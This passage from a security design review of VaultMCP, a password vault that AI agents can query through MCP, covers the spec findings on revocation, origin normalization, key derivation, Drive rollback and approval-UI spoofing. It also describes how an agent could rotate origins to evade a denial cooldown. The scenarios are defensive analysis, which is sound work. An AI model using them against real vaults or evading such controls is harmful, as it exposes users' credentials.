  - **§9.4 Case C (L573–L576):** Move `origins` and `account_identifier` into the conflict-escalation clause:
    > - If `password`, `notes`, `agent_access`, `origins`, or `account_identifier` differ between `L` and `R` -> **`USER_GUIDED_CONFLICT`** (never silently discard a password, note, access restriction, origin removal, or account identifier change).
    > - Else (only display metadata `label` or `tags` differ) -> deterministic LWW using `updated_at`, tie-broken by lexicographically greater `last_client_id`.
  - **§10.3 Scenario 3b (L749–L751):** Match the updated field list (`label`/`tags` only).
- **Verification status:** Open — apply to PR #20 before merge. *(Test coverage in Phase 2 issue #7.)*

---

### P1-06 — Unspecified local agent-credential hashing, locked-vault revocation precedence, non-terminal revocation wording, and cross-device SLA drift

- **Severity:** **Medium** *(ambiguity in revocation persistence and authentication storage)*
- **Affected file(s) & sections:** `docs/security/threat-model.md` §1 Core Flow #4 (L66), §2 (L89), §8 I-7 (L330); `docs/specs/vault-format-v1.md` §7.1–§7.4 (L420–L456); `docs/specs/protected-delivery-protocol.md` §3 (L52), §3.6 (L385–L386)
- **Attack / failure scenario:**
  1. **Unspecified token storage & hashing:** `threat-model.md` §2 requires storing "salted cryptographic hashes only" for per-agent MCP credentials, while `vault-format-v1.md` §7.1 calls the local broker store "non-authoritative". Neither spec defines agent token entropy, hash algorithm/encoding (e.g., per-agent 16B salt + SHA-256 for high-entropy CSPRNG tokens vs Argon2id), constant-time verification, or rotation.
  2. **Locked-vault evaluation order:** When the vault is locked, `agents[]` is unreadable. Neither spec specifies whether the local kill-switch store takes precedence over `vault_locked` (returning `agent_revoked` / `agent_not_registered` immediately before exposing vault-lock status).
  3. **Non-terminal revocation contradicts monotonicity:** `vault-format-v1.md` §7.4 (L450) allows "re-enabling access" by "explicitly issuing a higher-revision action after merge resolution" on the same `agent_id`. An offline device holding a delayed stale vault or merge can collide with a revoked `agent_id` that was later re-enabled.
  4. **Cross-device SLA wording drift:** `threat-model.md` §8 I-7 says "Instant revocation" without noting the cross-device eventual-consistency bound documented in `vault-format-v1.md` §7.4 (L452–L453).
- **Root cause:** Split ownership of agent identity/revocation between the vault spec and the broker without a unified lifecycle contract.
- **Concrete spec edit:**
  - **`vault-format-v1.md` §7.4 (L450):** Remove "or explicitly issuing a higher-revision action after merge resolution" — mandate that `"revoked"` is **permanently terminal** for a given `agent_id` in v1; re-enrollment requires generating a fresh UUIDv4 `agent_id`.
  - **`protected-delivery-protocol.md` §3 (L52):** Add normative agent-auth spec: 256-bit CSPRNG bearer tokens; local broker stores only `(agent_id, salt, SHA-256(salt || token), status_cache)` verified in constant time; check authentication and local revocation **before** `vault_locked` so unauthenticated/revoked callers fail closed immediately even when locked.
  - **`threat-model.md` §8 I-7 (L330):** Clarify: "Immediate locally (including in-flight approvals); propagated across devices on next vault sync (eventual consistency)."
- **Verification status:** Open — apply to PR #19/#20/#21 before merge. *(Implementation tracked in Phase 4 issues #12 and #15.)*

---

### P1-07 — Cross-spec origin-normalization mismatches (IDNA mode, dev loopback HTTP exception, trailing-dot hosts)

- **Severity:** **Medium** *(edge-case origin comparison divergence between storage and delivery checks)*
- **Affected file(s) & sections:** `docs/specs/vault-format-v1.md` §5.6 rules 3–4 (L303–L309), §11 (L769); `docs/specs/protected-delivery-protocol.md` §4 rules 1 & 3 (L410–L412)
- **Attack / failure scenario:**
  1. **IDNA transitional vs non-transitional:** `vault-format-v1.md` §5.6 cites "UTS #46 / RFC 5890–5895" without specifying processing mode, while `protected-delivery-protocol.md` §4 specifies **non-transitional** IDNA2008 / UTS #46. Characters such as `ß`, `ς`, and ZWJ normalize differently between modes, causing valid entries to fail matching or behave inconsistently across components.
  2. **Dev loopback HTTP exception:** `vault-format-v1.md` §5.6 rule 3 allows optional opt-in `http://localhost`, `http://127.0.0.1`, `http://[::1]`, whereas `protected-delivery-protocol.md` §4 rule 1 rejects ALL `http:` unconditionally in v1.
  3. **Trailing-dot FQDNs:** `vault-format-v1.md` §5.6 rule 4 rejects trailing-dot FQDNs unconditionally, while `protected-delivery-protocol.md` §4 rule 3 says "reject trailing-dot host variants if they do not match the canonical allowlist entry verbatim" (implying a trailing-dot allowlist entry could be accepted).
- **Root cause:** Independent phrasing of the same canonicalization contract in PR #20 and PR #21.
- **Concrete spec edit:**
  - **`vault-format-v1.md` §5.6 rule 4 (L307):** Specify **non-transitional** UTS #46 / IDNA2008 explicitly (matching `protected-delivery-protocol.md` §4 rule 3).
  - **`protected-delivery-protocol.md` §4 rule 3 (L412):** Tighten to: "Reject trailing-dot FQDNs (e.g., `https://example.com.`) unconditionally."
  - **Both specs:** Resolve the dev loopback exception (`vault-format-v1.md` §11 L769) — recommended for v1: enforce `https` unconditionally in both vault storage and broker delivery (no `http://` exception in v1).
- **Verification status:** Open — apply to PR #20 and PR #21 before merge. *(Shared helper + edge-case tests tracked in Phase 2 #6 and Phase 4 #17.)*

---

### P1-08 — Unresolved Argon2id `associated_data` vs HKDF choice, combined DoS work-factor ceiling gap, CSPRNG zero/failure check, and TOFU KDF display

- **Severity:** **Medium** *(key-derivation interop lock-in risk, mobile DoS bound, and RNG defense-in-depth)*
- **Affected file(s) & sections:** `docs/specs/vault-format-v1.md` §2.5 rule 5 (L111), §3.1 (L126–L142), §3.2 (L150), §3.4 (L179–L180), §11 (L767–L768); `docs/security/threat-model.md` T-09 (L253), T-10 (L254)
- **Attack / failure scenario:**
  1. **Unresolved KDF derivation path:** §11 leaves open whether v1 passes `kdf_ad` via RFC 9106 `associated_data` (`X`) directly or wraps output with `HKDF-SHA256(argon2id_raw_out, salt=kdf_salt, info="vaultmcp.vmcp.v1.kdf")`. Those produce incompatible keys for identical headers and block locking KAT vectors (issue #8).
  2. **Combined DoS work factor:** §3.1 enforces independent ceilings `m_cost <= 262144` (256 MiB) and `t_cost <= 16`. A tampered `vault.vmcp` header advertising `m=262144, t=16, p=8` passes parse validation and runs ~21× the proposed default work factor (`64 MiB, t=3`) *before* AEAD verification, freezing or OOM-killing mobile browsers.
  3. **CSPRNG failure / VM-snapshot caveat:** Neither §3.4 nor §4.2 explicitly mandates checking CSPRNG return errors and rejecting all-zero generated `kdf_salt`/`aead_nonce` values (guards against stubbed/broken RNGs). Note also that random 192-bit nonces survive multi-device offline edits and backup restores *only* when the host CSPRNG has fresh entropy (cloned VM snapshots with identical RNG state remain an operational caveat).
  4. **First-seen device KDF rollback:** While AAD blocks parameter tampering on an existing vault, a malicious Drive serving an *older authentic revision* created before a KDF parameter upgrade (still ≥ floor) silently downgrades brute-force cost on a brand-new device with no local watermark (TOFU).
- **Root cause:** Deferring RFC 9106 binding verification to Phase 2 without a single normative fallback, and checking KDF ceiling dimensions independently rather than jointly.
- **Concrete spec edit (`docs/specs/vault-format-v1.md`):**
  - **§3.3 & §11:** Lock one normative construction before issuing Phase 2 KAT vectors (#8) — prefer RFC 9106 `associated_data` directly (requiring the selected Rust/WASM crate to expose it, e.g., `argon2::Params::new` with `Params::data`), or lock HKDF-SHA256 explicitly if target crates omit `data`.
  - **§2.5 rule 5 & §3.1:** Add a combined DoS work-factor cap alongside per-parameter ceilings (e.g., `kdf_m_cost * kdf_t_cost <= 1_048_576`, i.e., max 256 MiB × 4 or 64 MiB × 16, pending Phase 2 benchmarks).
  - **§3.4 & §4.2:** Mandate failing closed on any CSPRNG error and asserting generated `kdf_salt` and `aead_nonce` are non-zero before sealing (generation-time guard; does not interfere with read-time KAT vectors). Document VM-snapshot cloned-RNG caveat briefly in §4.2.
  - **§9.2 (or `threat-model.md` T-10):** Note that first-seen unlock UI SHOULD display the envelope's `revision` and Argon2id `(m, t, p)` parameters for optional out-of-band verification.
- **Verification status:** Open — apply to PR #20 before merge. *(Benchmarks and KATs tracked in Phase 2 issues #6 and #8.)*

---

### P1-09 — Missing handling for Google Drive `vault.vmcp` deletion/disappearance when a local watermark exists

- **Severity:** **Medium** *(availability / rollback-via-deletion safety gap against Drive adversary)*
- **Affected file(s) & sections:** `docs/security/threat-model.md` §5.2 (L157–L179), §6 T-10 (L254); `docs/specs/vault-format-v1.md` §9.2–§9.3 (L516–L565)
- **Attack / failure scenario:** A compromised Google Drive or malicious insider deletes `vault.vmcp` from `appDataFolder` (returning HTTP 404). A client that treats "file not found" as "first-run user with no vault" offers to initialize a brand-new empty vault — discarding the existing local `(vault_id, highest_seen_revision, highest_seen_envelope_hash)` watermark, potentially breaking rollback resistance or causing a user to create a conflicting vault that loses access to encrypted recovery exports.
- **Root cause:** Rollback detection in §9.2 assumes Drive returns *some* `vault.vmcp` envelope; the absent-file case with a pre-existing local watermark is unspecified in both the threat register and conflict state machine.
- **Concrete spec edit:**
  - **`vault-format-v1.md` §9.2 & §9.3:** Add a `MISSING_REMOTE` branch to `FETCH_HEAD`: if no `vault.vmcp` exists in `appDataFolder` **and** a local watermark exists, transition to **`SUSPECTED_ROLLBACK`** (hard stop, alert user that the remote vault disappeared despite prior revision `N`, preserve local encrypted cache/watermark, require explicit user action to restore from export or intentionally re-initialize).
  - **`threat-model.md` §5.2 & §6:** Note Drive deletion/withholding explicitly alongside rollback under T-10 (or add a dedicated availability note referencing offline encrypted exports in §9).
- **Verification status:** Open — apply to PR #19/#20 before merge. *(Adapter test tracked in Phase 2 issue #7.)*

---

### P1-10 — Approval UI lacks Unicode/bidi/control sanitization for vault-sourced fields and explicit Punycode A-label display requirement

- **Severity:** **Medium** *(social-engineering / visual spoofing defense-in-depth)*
- **Affected file & section:** `docs/specs/protected-delivery-protocol.md`, §5.1 (L425–L433)
- **Attack / failure scenario:** §5.1 strips HTML, ANSI, control, and Unicode bidi-override characters from `intent_summary` only. An imported or maliciously modified `label`, `account_identifier`, or registered `agent.name` containing bidi overrides (e.g., `U+202E`) or zero-width characters can visually spoof text in the Approval UI (e.g., making `"Office"` resemble `"Home"`). Similarly, displaying decoded Unicode IDNs instead of ASCII Punycode A-labels (`xn--...`) exposes users to homograph confusion.
- **Root cause:** Sanitization applied only to the untrusted `intent_summary` field; missing display rule for IDN A-labels.
- **Recommended fix:** Apply the same plain-text control/bidi/zero-width stripping (and escaping) to `agent.name`, `label`, and `account_identifier` in the Approval UI; explicitly mandate rendering normalized IDN hosts as ASCII Punycode (`xn--...`) alongside any optional warning banner when an origin starts with `xn--`.
- **Verification status:** Tracked — Phase 4 issue #13 *(optional editorial addition to PR #21).*

---

### P1-11 — WASM `memory.grow` reallocation, allocator frees, and JS/WASM string boundary exposure not explicitly mitigated

- **Severity:** **Medium** *(warm-device memory exposure defense-in-depth)*
- **Affected file(s) & sections:** `docs/specs/vault-format-v1.md` §3.4 (L181–L186); `docs/security/threat-model.md` §5.4 (L195), T-17 (L261)
- **Attack / failure scenario:** Both docs honestly note immutable JavaScript strings cannot be deterministically zeroized, but neither covers two Rust/WASM-specific leaks: (1) WASM linear memory `memory.grow` detaches and reallocates the backing `ArrayBuffer`, leaving freed pages containing Argon2id working memory, derived keys, or plaintext JSON in host process memory before the new buffer is wiped; (2) dynamic growth of Rust `Vec<u8>` / `String` (e.g., during JSON encoding/decoding) frees the previous allocation without zeroizing it. Additionally, `wasm-bindgen` marshaling of Rust `String` copies secrets into GC-managed UTF-16 JS heap strings.
- **Root cause:** `ZeroizeOnDrop` handles final drops, not reallocations or `memory.grow` transitions.
- **Recommended fix:** In Phase 2 Rust/WASM core (#6), pass secret bytes as `Uint8Array` views or fixed-capacity `Zeroizing` buffers (never `String` across `wasm-bindgen` for passwords/keys), wipe Argon2id scratch buffers explicitly before any growth-inducing allocation, avoid unnecessary `Vec` reallocations during secret serialization, and document whether a zeroizing allocator wrapper is feasible given binary-size/performance budgets.
- **Verification status:** Tracked — Phase 2 issue #6 *(PWA boundary hygiene also verified in Phase 3 issue #9 and #17).*

---

### P1-12 — Local browser 256-bit bearer-token requirement mismatches native Chromium `--remote-debugging-port` authentication

- **Severity:** **Medium** *(spec-to-platform mismatch risking fragile or falsely assumed local IPC authentication)*
- **Affected file & section:** `docs/specs/protected-delivery-protocol.md`, §7.1 (L499–L505)
- **Attack / failure scenario:** §7.1 specifies connecting to the local browser via Unix domain socket (`0600`) or loopback TCP authenticated by a "per-launch random 256-bit bearer token". Native Chromium CDP (`--remote-debugging-port`) does not natively enforce an arbitrary bearer-token header (its WebSocket capability path uses a 122-bit UUIDv4, and `/json` discovery endpoints sit on the same port without bearer auth), and recent Chrome builds restrict remote debugging on the default user profile. Naive implementers could expose an unauthenticated loopback debugging port or assume auth that Chromium does not enforce.
- **Root cause:** Protocol-level transport requirement written without accounting for actual Chromium/BiDi process-launch authentication mechanisms.
- **Recommended fix:** Prefer `--remote-debugging-pipe` (inherited anonymous file descriptors with zero TCP listener and zero filesystem socket) or require a dedicated broker-owned Unix-socket/named-pipe proxy wrapper that enforces `0600` ACLs, peer credentials, and the 256-bit bearer token before forwarding to an isolated browser instance.
- **Verification status:** Tracked — Phase 4 issue #14 *(resolve alongside §14 Open Question #4).*

---

### P1-13 — Master-password rotation recovery-copy cleanup, Drive revision purge, and concurrent-rotation merge unspecified

- **Severity:** **Medium** *(post-compromise rotation hygiene and conflict edge case)*
- **Affected file & section:** `docs/specs/vault-format-v1.md`, §8.4 steps 3 & 10 (L489–L499)
- **Attack / failure scenario:**
  1. Step 3 saves "an encrypted local recovery copy of the previous `vault.vmcp` bytes before modifying anything" with no deletion lifecycle. If the user rotated their password due to **suspected compromise**, retaining the local copy (and older Google Drive file revisions) encrypted under the compromised password leaves historical vault contents exposed to cold-device theft or Drive compromise.
  2. Step 10 routes concurrent edits during password rotation into `DIVERGED_EDITS` without specifying whether the merged result must be sealed under the **new** password and KDF parameters (requiring user confirmation if both devices rotated passwords simultaneously).
- **Root cause:** Migration workflow focused on crash-safety without defining post-commit cleanup or dual-rotation semantics.
- **Recommended fix:** Prompt the user to delete the local recovery copy after verifying unlock with the new password (and surface an explicit reminder to purge old Drive revisions when rotating due to compromise). On `DIVERGED_EDITS` during rotation, abort auto-merge and require explicit user confirmation before re-encrypting the merged state under the chosen master password and KDF parameters.
- **Verification status:** Tracked — Phase 3 issue #11 *(Drive revision inspection/purge check in Phase 2 issue #7).*

---

### P1-14 — Cross-spec status enum, tool argument, schema `status`/`error_code` pairing, conflict filename metadata, and version-history wording drift

- **Severity:** **Low** *(editorial and minor metadata/schema-tightening inconsistencies)*
- **Affected file(s) & sections:**
  - `docs/security/threat-model.md` L6, §1 Core Flows #1 & #3 (L63, L65), §5.2 (L171), §7 Hops 1, 4, 8 & Rejected Path (L284, L287, L291, L304)
  - `docs/specs/vault-format-v1.md` §2.1 (L38), §9.5 (L595–L599)
  - `docs/specs/protected-delivery-protocol.md` §3.3–§3.4 (L177–L308)
- **Details:**
  - **(a) Status enum drift:** `threat-model.md` lists `filled`, `denied`, `origin_mismatch`, `timeout`, `error`, `revoked`; `protected-delivery-protocol.md` §3.4 uses `status` ∈ `{"filled", "denied", "failed"}` plus `error_code`.
  - **(b) Tool argument drift:** `threat-model.md` §7 Hop 4 shows `request_fill(login_id, origin, target)` (omitting `intent_summary`); `protected-delivery-protocol.md` §3.3 requires `(login_id, target_url, browser_target, intent_summary[, submit_mode])`.
  - **(c) JSON Schema `status`/`error_code` pairing:** `protected-delivery-protocol.md` §3.4 prose restricts `status: "denied"` to `approval_denied`/`approval_timeout`, yet the JSON Schema allows any `error_code` with either `"denied"` or `"failed"` (add `if/then` constraint, and note runtime validator enforcement of `error_code === error.code`).
  - **(d) Conflict copy filename metadata:** `vault-format-v1.md` §9.5 names conflict files `vault.conflict-<YYYYMMDDTHHMMSSZ>-rev<N>-<client_prefix>.vmcp` on Drive, exposing conflict timestamp, revision counter, and 8-hex-char client ID prefix — slightly diverging from `threat-model.md` §5.2's "Fixed opaque filename" wording (no secrets, origins, or labels leaked; low correlation risk aligned with T-11). Either use an opaque random suffix or document this exception in `threat-model.md` §5.2.
  - **(e) "Encrypted version history" wording:** Clarify in `threat-model.md` that this refers to Drive-managed revision history of `vault.vmcp` (no separate version-history file format exists in `vault-format-v1.md`).
  - **(f) Companion spec link:** `threat-model.md` L6 refers to "Phase 1 companion document" generically rather than linking `docs/specs/vault-format-v1.md` and `docs/specs/protected-delivery-protocol.md`.
- **Concrete spec edit:** Align `threat-model.md` §1, §5.2, §7 and header links to `protected-delivery-protocol.md` §3.3–§3.4 and `vault-format-v1.md` §9.5; add `if/then` pairing constraint in `protected-delivery-protocol.md` §3.4; clarify opaque random suffix (or document exception) in `vault-format-v1.md` §9.5.
- **Verification status:** Open — apply to PR #19/#20/#21 before merge.

---

### P1-15 — Unlock error uniformity uses `SHOULD` instead of `MUST`; audit hash-chain algorithm/truncation anchor unspecified; origin-rotation cooldown nuance

- **Severity:** **Low** *(hardening and audit-integrity detail)*
- **Affected file(s) & sections:** `docs/specs/vault-format-v1.md` §4.3 (L218); `docs/specs/protected-delivery-protocol.md` §11.1 (L714), §11.2 (L719–L740)
- **Details:**
  - **(a) Unlock error oracle:** `vault-format-v1.md` §4.3 states readers `SHOULD` avoid distinguishing "wrong password" from "tampered envelope" to untrusted callers. Tighten to **`MUST`** (AEAD already prevents JSON/padding oracles; uniform error wording removes any residual hint).
  - **(b) Audit log hash chain:** `protected-delivery-protocol.md` §11.2 includes `prev_event_hash` without specifying the hash algorithm (SHA-256), canonical serialization (e.g., RFC 8785 JCS), genesis value for event 0, or a separate head-hash anchor to detect whole-log truncation (tail truncation is undetectable with an unanchored chain).
  - **(c) Denial cooldown scope:** `protected-delivery-protocol.md` §11.1 keys denial cooldown by `(agent_id, login_id, origin)`. On a login with multiple origins (up to 32), an agent can rotate origins to bypass that specific cooldown (still bounded by per-`(agent_id, login_id)` `3/10 min` and per-agent `5/min`).
- **Recommended fix:** Enforce uniform AEAD failure error (`MUST`) in Phase 2 #6; define canonical SHA-256 hash chain + genesis + anchored head hash in Phase 4 #15; consider keying denial cooldown on `(agent_id, login_id)` in Phase 4 #13.
- **Verification status:** Tracked — Phase 4 issue #15 *(plus #6 for §4.3 and #13 for cooldown).*

---

### P1-16 — Verified format/register math, sound core invariants, brand reference in reviewer checklist, and open Phase 2/4 validation items

- **Severity:** **Info** *(positive confirmations and tracking notes)*
- **Affected file(s) & sections:** `.meta/agents/vault-security-reviewer.md` L57; `docs/specs/vault-format-v1.md` §10.1, §11; `docs/specs/protected-delivery-protocol.md` §14
- **Observations:**
  - **Verified arithmetic (`vault-format-v1.md` §10.1):** Compact JSON payload serializes to exactly `1,837` bytes (`0x072D`); header spans `[0..136)` (136 bytes: 68B preamble + 32B KDF block + 28B AEAD block + 8B length); total size = `152 + L`; `magic` (`56 4d 43 50 56 4c 54 00`), `kdf_ad` (20 bytes), `65536` LE (`00 00 01 00`), `1837` LE (`2d 07 00 00 00 00 00 00`), and UUIDv4 version/variant bits are all exact.
  - **Verified threat register (`threat-model.md` §6):** 15 Mitigated + 6 Partially mitigated + 3 Accepted/Out of scope = 24 (`T-01`–`T-24`).
  - **Sound architectural decisions:** `drive.appdata`-only OAuth scope, zero-knowledge `appDataFolder`, hard protocol-level MCP secret blindness, explicit no-recovery policy with exact Phase 3 onboarding copy, no compression before encryption (CRIME/zip-bomb avoidance), and no browser extension.
  - **Reviewer checklist hygiene:** `.meta/agents/vault-security-reviewer.md` Phase 5 checklist (L57) still references a specific utility brand name (`"three Naturgy accounts"`) whereas all three specs use generic utility-portal placeholders (left untouched per review-only scope; maintainer may generalize in a follow-up meta commit).
  - **Open design questions carried forward:** Argon2id mobile WASM benchmarks (`vault-format-v1.md` §11, issue #6); Drive v3 `If-Match` / conditional-write support (`vault-format-v1.md` §11, issue #7); 90-day tombstone retention window (issue #7/#10); cloud-browser provider capability verification (`protected-delivery-protocol.md` §14 #1, issue #14); audit-log retention policy (§14 #5, issue #15).
- **Verification status:** Tracked — Phase 5 issue #18 *(and target Phase 2/4 issues noted above).*

---

## 6. Cross-Spec Consistency Matrix

| Topic | `threat-model.md` (PR #19) | `vault-format-v1.md` (PR #20) | `protected-delivery-protocol.md` (PR #21) | Consistency Result |
| --- | --- | --- | --- | --- |
| Argon2id defaults / floors / salt | References companion spec (floors required) | `m=65536` (19456–262144), `t=3` (2–16), `p=1` (1–8), salt 16B, out 32B | References `vault-format-v1.md` | **Partial** — AD vs HKDF & combined ceiling open (**P1-08**) |
| XChaCha20-Poly1305 nonce | CSPRNG nonce (length delegated) | 24B (192-bit) fresh CSPRNG per write | N/A | **Consistent** (add RNG error/zero check, **P1-08**) |
| AEAD AAD coverage | Version, UUID, revision, KDF params, parent hash | Entire 136B header verbatim (`[0..136)`) | N/A | **Consistent** (exact byte layout verified) |
| UUID / revision / `parent_hash` / rollback | Monotonic watermark; stale rev rejected | `vault_id` UUIDv4, `rev` `1..2^53-1`, SHA-256 chain, local watermark | N/A | **Partial** — Drive deletion case missing (**P1-09**) |
| Master password rotation | Re-encrypt, fresh salt/nonce; no recovery | §8.4 exact 11-step sequence | N/A | **Partial** — recovery copy cleanup & dual rotation open (**P1-13**) |
| OAuth scope | `drive.appdata` only + PKCE + `state` | `appDataFolder` only (scope delegated) | N/A | **Consistent** |
| Approval TTL / single-use / revocation | Short TTL, single-use, live revocation re-check, cancel in-flight | `agents[]` synced, revocation wins merge | 60s TTL, HMAC + `approval_nonce` | **Divergent** — live revocation re-check & cancel missing (**P1-01**); `isolation_mode` missing (**P1-02**); non-terminal wording (**P1-06**) |
| Origin & form-action timing (TOCTOU) | Exact HTTPS, frame, `<form action>` pre-fill | Canonical normalization (§5.6) | Live CDP/BiDi checks (§4, §6) | **Divergent** — IDNA mode / loopback / trailing dot (**P1-07**); HTML `form` attr / pre-write check / isolated world (**P1-03**) |
| `list_logins` metadata & schemas | Metadata only; no secrets | 6-field allowlist; `origins` 0..32, `tags` 0..16 Unicode | 6-field allowlist; `origins` 1..32, `tags` 0..32 ASCII, `logins` ≤500 | **Divergent** — access filtering & schema mismatch (**P1-04**) |
| Cloud-browser residual risks | Pre-planted scripts, CDP/JS/screenshot, hypervisor | N/A | Atomic fallback omits pre-planted scripts & `agent_channels_suspended` check | **Divergent** — align disclosures & handshake (**P1-02**) |
| Error messages / oracles | Generic codes; no traces or secrets | §4.3 `SHOULD` uniform auth failure | §3.5–§3.6 fixed static templates; `agent_access_disabled` | **Partial** — tighten `SHOULD`→`MUST` (**P1-15**); collapse `agent_access_disabled` if hidden (**P1-04**) |
| Downgrade / version handling | Fail closed on unknown/tampered header | `format_version` + `schema_version` matrix; reject unknown/0 | Protocol version `1`; unknown capability schema fails closed | **Consistent** (TOFU KDF display note in **P1-08**) |
| Conflict resolution | Optimistic concurrency + conflict alert | State machine + entry-level merge rules (§9.3–§9.4) | N/A | **Partial** — `origins`/`account_identifier` in LWW (**P1-05**) |
| Terminology / filenames / statuses | `filled`/`denied`/`origin_mismatch`/`timeout`/`error`/`revoked`; "fixed opaque filename"; "encrypted version history"; `origin`/`target` | `vault.conflict-<ts>-rev<N>-<prefix>.vmcp` | `filled`/`denied`/`failed` + `error_code`; `target_url`/`browser_target`/`intent_summary` | **Divergent** — editorial alignment (**P1-14**) |

---

## 7. Residual Risks Accepted by Design (v1)

Consistent with `docs/security/threat-model.md` §4, §6, and §10, the following residual risks remain accepted by design for VaultMCP v1 and are **not** bugs in the specifications:

1. **Cloud-browser runtime / hypervisor compromise (T-23, T-24):** Once a credential is injected into a third-party cloud browser, browser-level isolation is defense-in-depth, not a hard protocol guarantee. A compromised provider, hypervisor, or pre-planted page script (in non-isolated fallback mode) can observe submitted credentials. Users should authorize only accounts whose risk profile permits cloud execution.
2. **Traffic analysis against Google Drive (T-11):** Drive observes upload timestamps, approximate blob size, and API frequency. No padding or dummy uploads are performed in v1.
3. **First-seen device rollback (TOFU, T-10):** A brand-new device with no local watermark cannot detect a Drive rollback performed before its first unlock without out-of-band comparison of the revision number.
4. **Compromised OS kernel / root malware / live keylogger (T-19):** Defending a user-space vault against an active OS-level compromise on the user's own unlocked machine is outside v1 scope.
5. **Warm-device memory dump before auto-lock (T-17):** Physical or local access to an already-unlocked host before idle lock triggers can expose active session state in RAM (including transient JS GC copies).
6. **Residual human approval error (T-05):** Even with trusted/untrusted field separation, focus guards, and cooldowns, a distracted user can manually approve a deceptive request.
7. **Post-fill local OS/desktop observation (T-04):** If an agent is independently granted unrestricted OS screenshot/accessibility tools outside VaultMCP, it can observe screen state separately from MCP.

---

## 8. Phase 1 Exit-Criteria Assessment (Issue #5)

| Acceptance Criterion (Issue #5) | Status | Assessment |
| --- | --- | --- |
| Written security design review report committed to `docs/security/phase-1-design-review.md` | **In progress (uncommitted)** | Report written at `docs/security/phase-1-design-review.md`; not yet committed per review instructions. |
| All `Critical` and `High` findings remediated in the Phase 1 spec documents and re-verified | **NOT MET (BLOCKED)** | 0 `Critical`, **4 open `High` findings** (`P1-01`, `P1-02`, `P1-03`, `P1-04`) must be applied to PR #20 and PR #21 and re-verified. |
| All remaining `Medium`/`Low` items either resolved or explicitly logged as tracked implementation requirements in Phase 2–4 sub-issues | **Partially met** | All 9 `Medium` and 2 `Low` items are explicitly dispositioned (6 open spec edits on PRs #19/#20/#21; 5 tracked to Phase 2–4 issues #6, #11, #13, #14, #15 — add cross-references on those GitHub issues when merging). |
| Explicit maintainer sign-off recorded confirming Phase 1 exit criteria are met | **NOT MET (PENDING)** | Pending `@Jon2G` sign-off in Section 9 after remediation and re-verification. |

---

## 9. Maintainer Sign-Off (PENDING)

**Status: `PENDING` — Do NOT start Phase 2 implementation and do NOT store any real credentials until signed off.**

### Required Sequence Before Sign-Off

1. **Apply edits to PR #19 (`docs/security/threat-model.md`):** Remediate P1-06 (I-7 cross-device SLA wording), P1-09 (Drive deletion note), and P1-14 (companion links, status enum / tool arg / version-history wording).
2. **Apply edits to PR #20 (`docs/specs/vault-format-v1.md`):** Remediate **High P1-04** (`list_logins` access filtering & `tags`/`origins` alignment), plus P1-05 (Case C `origins`/`account_identifier`), P1-06 (terminal `"revoked"`), P1-07 (non-transitional IDNA & HTTP policy), P1-08 (lock `associated_data` vs HKDF, combined DoS cap, CSPRNG check, TOFU display), P1-09 (`MISSING_REMOTE`), and P1-14d (conflict filename).
3. **Apply edits to PR #21 (`docs/specs/protected-delivery-protocol.md`):** Remediate **High P1-01** (live revocation/lock/origin re-checks & in-flight cancellation), **High P1-02** (`isolation_mode` in `approval_mac`, capability handshake, pre-planted-script risk), **High P1-03** (HTML `form` attribute association, rule 7 pre-write checks, isolated-world injection), **High P1-04** (`list_logins` schema/regex/`agent_access_disabled` alignment), plus P1-06 (agent token hashing & locked-vault precedence), P1-07 (trailing-dot & HTTP policy), and P1-14c (`status`/`error_code` schema pairing).
4. **Recommended merge order:** Merge **PR #19** → **PR #20** → **PR #21** (updating cross-document relative links once paths land on `main`), then re-verify all 4 `High` findings against the updated PR diffs.
5. **Log tracked items on GitHub issues:** Copy links for P1-10 (#13), P1-11 (#6), P1-12 (#14), P1-13 (#11), P1-15 (#6, #13, #15), and P1-16 (#7, #14, #18) into their respective Phase 2–5 sub-issues.
6. **Re-run verification & update this report:** Mark remediated findings `Verified` (confirming 0 open `Critical` and 0 open `High` findings), flip Gate Verdict from `BLOCKED` to `PASS`, and commit `docs/security/phase-1-design-review.md` alongside maintainer sign-off.

### Sign-Off Record

| Role | Name | Decision | Date | Notes |
| --- | --- | --- | --- | --- |
| Security Review | Phase 1 Design Review (per `.meta/agents/vault-security-reviewer.md`) | `BLOCKED` (0 Critical, 4 High open) | 2026-12-24 | Re-verify after PR #20 and PR #21 edits land. |
| Repository Maintainer | `@Jon2G` | **PENDING** | — | Explicit approval required to unlock Phase 2. |
